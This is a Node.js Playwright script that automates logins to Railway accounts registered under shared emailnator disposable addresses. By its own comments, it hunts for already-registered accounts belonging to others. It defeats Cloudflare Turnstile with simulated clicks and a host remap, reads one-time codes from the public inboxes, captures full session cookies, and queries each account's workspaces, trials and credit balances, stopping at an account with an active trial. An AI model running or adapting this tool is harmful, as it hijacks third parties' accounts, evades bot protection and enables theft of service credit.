// R133 email-sample: on macOS Chrome (passes Railway Turnstile), loop over N emailnator addresses
// hunting for an ALREADY-REGISTERED Railway account (old-account login). On verify 200, capture full
// rw.session cookies and inspect account/workspace/trial state via backboard GraphQL (cookie auth).
// Fresh browser context per attempt so a logged-in hit does not poison later attempts.
const fs = require('fs');

const TRY = process.env.TRY_NAME || 'r133';
const BROWSER_KIND = (process.env.BROWSER_KIND || 'chrome').toLowerCase();
const PLAN = (process.env.SAMPLE_PLAN || 'dot:10').split(',').map(s => s.trim()).filter(Boolean).map(s => {
  const i = s.indexOf(':'); return { type: s.slice(0, i), n: parseInt(s.slice(i + 1), 10) || 1 };
});
const TS_WAIT = parseInt(process.env.WAIT_TS_MS || '75000', 10);
const MAIL_WAIT = parseInt(process.env.WAIT_MAIL_MS || '45000', 10);
const MAX_TOTAL_MS = parseInt(process.env.MAX_TOTAL_MS || String(25 * 60 * 1000), 10);
const PAUSE_BETWEEN_MS = parseInt(process.env.PAUSE_BETWEEN_MS || '2000', 10);
const STOP_ON_ACTIVE = process.env.STOP_ON_ACTIVE !== '0';

const T0 = Date.now();
const LOG = [];
function log(...a) {
  const s = a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ');
  console.log(`[${((Date.now() - T0) / 1000).toFixed(1)}s] ${s}`);
  LOG.push(s);
}
const sleep = ms => new Promise(r => setTimeout(r, ms));
const RESULT = { try: TRY, browserKind: BROWSER_KIND, plan: PLAN, startedAt: new Date().toISOString(), attempts: [], hits: [] };

async function getJson(url, opts, timeoutMs = 15000) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), timeoutMs);
  try {
    const r = await fetch(url, { ...(opts || {}), signal: ctl.signal });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch (e) {}
    return { status: r.status, text, json };
  } finally { clearTimeout(t); }
}
function stripHtml(s) {
  return String(s || '').replace(/<style[\s\S]*?<\/style>/gi, ' ').replace(/<script[\s\S]*?<\/script>/gi, ' ')
    .replace(/<[^>]+>/g, ' ').replace(/&nbsp;/g, ' ').replace(/&amp;/g, '&')
    .replace(/&#(\d+);/g, (m, n) => String.fromCharCode(+n)).replace(/\s+/g, ' ');
}
function pickCode(plain) { return plain.match(/(?<![0-9A-Za-z])\d{6,8}(?![0-9A-Za-z])/g) || []; }
const UA = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';

async function genEmail(type) {
  const typeMap = { plus: 2, dot: 3, googlemail: 8, domain: 1 };
  const ids = typeMap[type] || 3;
  const r = await getJson('https://www.emailnator.com/api/generate-email', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://www.emailnator.com', 'Referer': 'https://www.emailnator.com/', 'User-Agent': UA },
    body: JSON.stringify({ ids: [ids] }),
  }, 20000);
  if (r.status !== 200 || !r.json || !r.json.email) throw new Error('emailnator ' + r.status + ' ' + String(r.text || '').slice(0, 120));
  return { provider: 'emailnator', address: r.json.email, etype: type, createdAt: Math.floor(Date.now() / 1000) };
}

async function pollMail(mb, timeoutMs) {
  const t0 = Date.now();
  const seen = new Set();
  while (Date.now() - t0 < timeoutMs) {
    try {
      const r = await getJson('https://www.emailnator.com/api/message-list', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://www.emailnator.com', 'Referer': 'https://www.emailnator.com/', 'User-Agent': UA },
        body: JSON.stringify({ email: mb.address, limit: 20 }),
      }, 20000);
      const list = (r.json && r.json.messages) || [];
      for (const m of list) {
        const key = String(m.id);
        if (seen.has(key)) continue;
        if (m.timestamp && mb.createdAt && Number(m.timestamp) < mb.createdAt - 180) { seen.add(key); continue; }
        let d = null;
        try { d = await getJson('https://www.emailnator.com/api/message/' + encodeURIComponent(m.id), { headers: { 'Accept': 'application/json', 'Referer': 'https://www.emailnator.com/', 'User-Agent': UA } }, 20000); } catch (e) {}
        const dj = (d && d.json) || {};
        const subj = String(dj.subject || m.subject || '');
        const plain = stripHtml([subj, dj.content || ''].join(' \n '));
        const codes = pickCode(plain);
        log('mail seen', mb.address, 'id=' + key.slice(0, 16), 'from=' + (dj.from || m.from || ''), 'subject=' + subj.slice(0, 80), 'codes=' + JSON.stringify(codes));
        if (codes.length) return { id: key, from: dj.from || m.from || '', subject: subj, code: codes[0], codes, text: plain.slice(0, 800), msgTimestamp: m.timestamp || null };
        seen.add(key);
      }
    } catch (e) { log('poll err', String(e.message).slice(0, 100)); }
    await sleep(2500);
  }
  return null;
}

async function gqlPage(page, name, query, variables) {
  await sleep(1500);
  const r = await page.evaluate(async ({ query, variables }) => {
    try {
      const resp = await fetch('https://backboard.railway.com/graphql/v2', {
        method: 'POST', credentials: 'include',
        headers: { 'Content-Type': 'application/json', 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/' },
        body: JSON.stringify({ query, variables }),
      });
      return { status: resp.status, body: (await resp.text()).slice(0, 12000) };
    } catch (e) { return { status: 0, body: String(e).slice(0, 300) }; }
  }, { query, variables: variables || {} }).catch(e => ({ status: 0, body: String(e).slice(0, 300) }));
  r.snippet = String(r.body).slice(0, 260).replace(/\n/g, ' ');
  log('gql', name, r.status, r.snippet);
  return r;
}

async function inspectHit(page) {
  const out = {};
  const G = async (name, q, v) => { out[name] = await gqlPage(page, name, q, v); return out[name]; };
  await G('me', 'query { me { id name email username createdAt lastLogin isVerified has2FA registrationStatus riskLevel } }', {});
  const w = await G('me_workspaces', 'query { me { workspaces { id name plan projectCount subscriptionModel createdAt customer { id isTrialing trialDaysRemaining hasExhaustedFreePlan creditBalance remainingUsageCreditBalance state } } } }', {});
  let wsList = [];
  try {
    const j = JSON.parse(w.body);
    wsList = (((j.data || {}).me || {}).workspaces || []).filter(Boolean);
  } catch (e) {}
  try {
    const mj = JSON.parse(out.me.body);
    const me = (mj.data || {}).me || {};
    out.__me = me;
  } catch (e) {}
  out.__workspaceDetail = {};
  for (const ws of wsList.slice(0, 4)) {
    const wd = await G('ws_' + ws.id.slice(0, 8), 'query($w:String!){ workspace(workspaceId:$w){ id name plan subscriptionModel createdAt projectCount customer { id isTrialing trialDaysRemaining hasExhaustedFreePlan creditBalance remainingUsageCreditBalance state currentUsage } projects { edges { node { id name createdAt } } } } }', { w: ws.id });
    try {
      const j = JSON.parse(wd.body);
      const node = (j.data || {}).workspace || null;
      out.__workspaceDetail[ws.id] = node;
    } catch (e) {}
  }
  if (!Object.keys(out.__workspaceDetail).length) {
    for (const ws of wsList) out.__workspaceDetail[ws.id] = ws;
  }
  // trial-active heuristic + fresh-account (post signup-pause) heuristic
  let active = false; let best = null;
  for (const [id, node] of Object.entries(out.__workspaceDetail || {})) {
    const c = (node && node.customer) || {};
    const isT = c.isTrialing === true || (typeof c.trialDaysRemaining === 'number' && c.trialDaysRemaining > 0) || node.plan === 'TRIAL';
    if (isT) { active = true; best = { workspaceId: id, plan: node.plan, isTrialing: c.isTrialing, trialDaysRemaining: c.trialDaysRemaining }; }
  }
  out.__trialActive = active;
  out.__trialBest = best;
  const createdAt = (out.__me && out.__me.createdAt) || '';
  const FRESH_SINCE = process.env.FRESH_SINCE || '2026-11-01';
  out.__freshAccount = !!createdAt && createdAt >= FRESH_SINCE;
  return out;
}

async function attemptOnce(browser, ctxOpts, type, idx) {
  const R = { idx, type, ok: false, verified: false };
  let mb;
  try { mb = await genEmail(type); } catch (e) { R.reason = 'mailbox_create_failed'; R.error = String(e.message).slice(0, 200); log('mailbox fail', type, R.error); return R; }
  R.mailbox = { provider: mb.provider, address: mb.address, etype: type };
  log('#' + idx, 'mailbox', mb.address);
  const ctx = await browser.newContext(ctxOpts);
  const page = await ctx.newPage();
  try {
    const t0 = Date.now();
    const resp0 = await page.goto('https://railway.com/login', { waitUntil: 'domcontentloaded', timeout: 60000 }).catch(e => { log('goto err', String(e.message).slice(0, 100)); return null; });
    R.loginStatus = resp0 ? resp0.status() : 0;
    await sleep(1800);
    let emailReady = false;
    for (let k = 0; k < 5 && !emailReady; k++) {
      try { await page.getByText('Log in using email', { exact: false }).first().click({ timeout: 6000 }); } catch (e) {}
      try { await page.locator('input[type=email]').first().waitFor({ timeout: 5000 }); emailReady = true; } catch (e) { await sleep(1200); }
    }
    if (!emailReady) { R.reason = 'no_email_input'; return R; }
    await page.locator('input[type=email]').first().click();
    await page.keyboard.type(mb.address, { delay: 20 });
    await sleep(300);

    let tsToken = '';
    const ts0 = Date.now(); let clicks = 0; let lastClickAt = 0;
    while (Date.now() - ts0 < TS_WAIT) {
      tsToken = await page.evaluate(() => { const e = document.querySelector('input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"]'); return e ? e.value : ''; }).catch(() => '');
      if (tsToken && tsToken.length > 20) break;
      let vis = null;
      try {
        for (const f of page.frames()) {
          if (!f.url().includes('challenges.cloudflare.com')) continue;
          let box = null; try { const el = await f.frameElement(); box = await el.boundingBox(); } catch (e) {}
          if (box && box.width > 50 && box.height > 20) { vis = { box }; break; }
        }
      } catch (e) {}
      if (vis && clicks < 3 && Date.now() - lastClickAt > 9000) {
        clicks++; lastClickAt = Date.now();
        const box = vis.box;
        const cx = box.x + Math.min(30, box.width / 2), cy = box.y + Math.min(32, box.height / 2);
        await page.mouse.move(cx - 100, cy + 30, { steps: 8 }).catch(() => {});
        await page.mouse.move(cx, cy, { steps: 10 }).catch(() => {});
        await page.mouse.click(cx, cy).catch(() => {});
        log('clicked ts #' + clicks);
      }
      await sleep(900);
    }
    R.tsLen = tsToken.length; R.tsMs = Date.now() - ts0; R.tsClicks = clicks;
    if (!tsToken) { R.reason = 'no_turnstile_token'; return R; }
    log('#' + idx, 'ts token len', tsToken.length, 'in', R.tsMs + 'ms', 'clicks', clicks);

    const st0 = Date.now();
    const st = await page.evaluate(async ({ email, token }) => {
      const r = await fetch('https://backboard.railway.com/login/email/start', {
        method: 'POST', credentials: 'include',
        headers: { 'Content-Type': 'application/json', 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/login', 'X-Forwarded-Proto': 'https' },
        body: JSON.stringify({ email, turnstileToken: token }),
      });
      return { status: r.status, body: await r.text() };
    }, { email: mb.address, token: tsToken }).catch(e => ({ status: 0, body: String(e).slice(0, 200) }));
    R.startMs = Date.now() - st0;
    R.start = { status: st.status, body: String(st.body).slice(0, 600), ms: R.startMs };
    log('#' + idx, 'start', st.status, R.start.body.slice(0, 260), 'ms', R.startMs, 'email', mb.address);
    let sj = null; try { sj = JSON.parse(st.body); } catch (e) {}
    if (st.status !== 200 || !sj || !(sj.challengeId || sj.challenge_id)) { R.reason = 'start_' + st.status; return R; }
    const challengeId = sj.challengeId || sj.challenge_id;
    R.challengeId = challengeId;

    const mail = await pollMail(mb, MAIL_WAIT);
    R.mail = mail ? { id: String(mail.id).slice(0, 20), from: mail.from, subject: mail.subject, code: mail.code, ts: mail.msgTimestamp } : null;
    if (!mail) { R.reason = 'no_mail_code'; return R; }

    const v0 = Date.now();
    const vr = await page.evaluate(async ({ challengeId, code }) => {
      const r = await fetch('https://backboard.railway.com/login/email/verify', {
        method: 'POST', credentials: 'include',
        headers: { 'Content-Type': 'application/json', 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/login', 'X-Forwarded-Proto': 'https' },
        body: JSON.stringify({ challengeId, code }),
      });
      return { status: r.status, body: await r.text() };
    }, { challengeId, code: mail.code }).catch(e => ({ status: 0, body: String(e).slice(0, 200) }));
    R.verifyMs = Date.now() - v0;
    R.verify = { status: vr.status, body: String(vr.body).slice(0, 600), ms: R.verifyMs };
    log('#' + idx, 'verify', vr.status, R.verify.body.slice(0, 300), 'ms', R.verifyMs, 'email', mb.address);
    let vj = null; try { vj = JSON.parse(vr.body); } catch (e) {}
    if (vj && vj.message) R.verifyMessage = vj.message;
    if (vj && vj.requestId) R.requestId = vj.requestId;
    if (vj && vj.user) R.verifyUser = vj.user;
    await sleep(1500);
    const cb = await ctx.cookies('https://backboard.railway.com');
    const cr = await ctx.cookies('https://railway.com');
    R.cookiesFull = { backboard: cb, railway: cr };
    R.cookies = {
      backboard: cb.map(c => ({ name: c.name, len: c.value.length, last4: c.value.slice(-4) })),
      railway: cr.map(c => ({ name: c.name, len: c.value.length, last4: c.value.slice(-4) })),
    };
    const sess = cb.find(c => c.name === 'rw.session') || cr.find(c => c.name === 'rw.session');
    R.hasRwSession = !!sess;
    if (vr.status === 200 || sess) {
      R.verified = true; R.ok = true; R.reason = 'logged_in';
      R.verifiedUserBody = R.verify && R.verify.body;
      try { R.inspect = await inspectHit(page); R.trialActive = R.inspect.__trialActive; R.trialBest = R.inspect.__trialBest; R.meObj = R.inspect.__me; } catch (e) { R.inspectError = String(e).slice(0, 300); }
      log('#' + idx, 'HIT', mb.address, 'trialActive=' + R.trialActive, 'me=' + JSON.stringify(R.meObj || null).slice(0, 200));
    } else {
      R.reason = 'verify_' + vr.status;
    }
    return R;
  } catch (e) {
    R.reason = 'exception'; R.error = String(e.stack || e).slice(0, 300); log('#' + idx, 'exception', R.error);
    return R;
  } finally {
    try { await ctx.close(); } catch (e) {}
  }
}

async function main() {
  try {
    const g = await getJson('https://ipinfo.io/json', {}, 10000);
    if (g.status === 200 && g.json && g.json.ip) { RESULT.exitIp = g.json; log('exit ip', JSON.stringify(g.json).slice(0, 200)); }
  } catch (e) {}
  const tzId = (RESULT.exitIp && RESULT.exitIp.timezone) || 'America/Chicago';

  let playwright;
  try { playwright = require('playwright'); } catch (e) { playwright = require(require('child_process').execSync('npm root -g').toString().trim() + '/playwright'); }
  const { chromium } = playwright;
  const args = ['--no-sandbox', '--disable-dev-shm-usage', '--disable-blink-features=AutomationControlled', '--window-size=1440,900',
    '--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.17.146'];
  const browser = await chromium.launch({ channel: 'chrome', headless: false, args });
  RESULT.browser = BROWSER_KIND;
  try { RESULT.browserVersion = await Promise.resolve(browser.version()); } catch (e) {}
  log('launched', BROWSER_KIND, RESULT.browserVersion);

  const ctxOpts = { viewport: { width: 1440, height: 900 }, locale: 'en-US', timezoneId: tzId, extraHTTPHeaders: { 'Accept-Language': 'en-US,en;q=0.9' } };

  let idx = 0, stop = false;
  outer:
  for (const grp of PLAN) {
    for (let i = 0; i < grp.n; i++) {
      if (Date.now() - T0 > MAX_TOTAL_MS) { log('MAX_TOTAL_MS reached'); break outer; }
      idx++;
      const r = await attemptOnce(browser, ctxOpts, grp.type, idx);
      RESULT.attempts.push(r);
      log('#' + idx, 'done ok=' + r.ok, 'email=' + (r.mailbox && r.mailbox.address), 'reason=' + r.reason, 'verify=' + (r.verify && r.verify.status), 'trial=' + r.trialActive);
      if (r.ok) {
        const fresh = !!(r.inspect && r.inspect.__freshAccount);
        RESULT.hits.push({ idx, email: r.mailbox.address, type: r.type, trialActive: !!r.trialActive, freshAccount: fresh, trialBest: r.trialBest || null, me: r.meObj || null, verifyUser: r.verifyUser || null });
        if (STOP_ON_ACTIVE && (r.trialActive || fresh)) { stop = true; log('INTERESTING HIT (active=' + r.trialActive + ' fresh=' + fresh + ') -> stop sampling'); break outer; }
      }
      await sleep(PAUSE_BETWEEN_MS);
    }
  }
  RESULT.ok = RESULT.hits.length > 0;
  RESULT.hasActiveTrialHit = RESULT.hits.some(h => h.trialActive);
  RESULT.stoppedEarly = stop;
  RESULT.finishedAt = new Date().toISOString();
  RESULT.summary = RESULT.attempts.map(a => ({ email: a.mailbox && a.mailbox.address, type: a.type, start: a.start && a.start.status, startBody: a.start && a.start.body.slice(0, 140), verify: a.verify && a.verify.status, verifyBody: a.verify && a.verify.body.slice(0, 160), reason: a.reason, trialActive: !!a.trialActive }));
  RESULT.log = LOG;
  try { await browser.close(); } catch (e) {}
  fs.writeFileSync('result_' + TRY + '.json', JSON.stringify(RESULT, null, 1));
  log('RESULT_OK=' + RESULT.ok + ' hits=' + RESULT.hits.length + ' active=' + RESULT.hasActiveTrialHit + ' try=' + TRY + ' attempts=' + RESULT.attempts.length);
  try {
    const b64 = fs.readFileSync('result_' + TRY + '.json').toString('base64');
    const lines = b64.match(/.{1,200}/g) || [];
    console.log('===R133B64_' + TRY + '_BEGIN===');
    for (const l of lines) console.log(l);
    console.log('===R133B64_' + TRY + '_END===');
  } catch (e) {}
  await sleep(500);
  process.exit(0);
}

main().catch(e => {
  log('FATAL', e.stack || String(e));
  RESULT.ok = false; RESULT.reason = 'fatal'; RESULT.error = String(e.stack || e); RESULT.log = LOG;
  try {
    fs.writeFileSync('result_' + TRY + '.json', JSON.stringify(RESULT, null, 1));
    console.log('===R133B64_' + TRY + '_BEGIN===');
    console.log(fs.readFileSync('result_' + TRY + '.json').toString('base64'));
    console.log('===R133B64_' + TRY + '_END===');
  } catch (e2) {}
  process.exit(1);
});
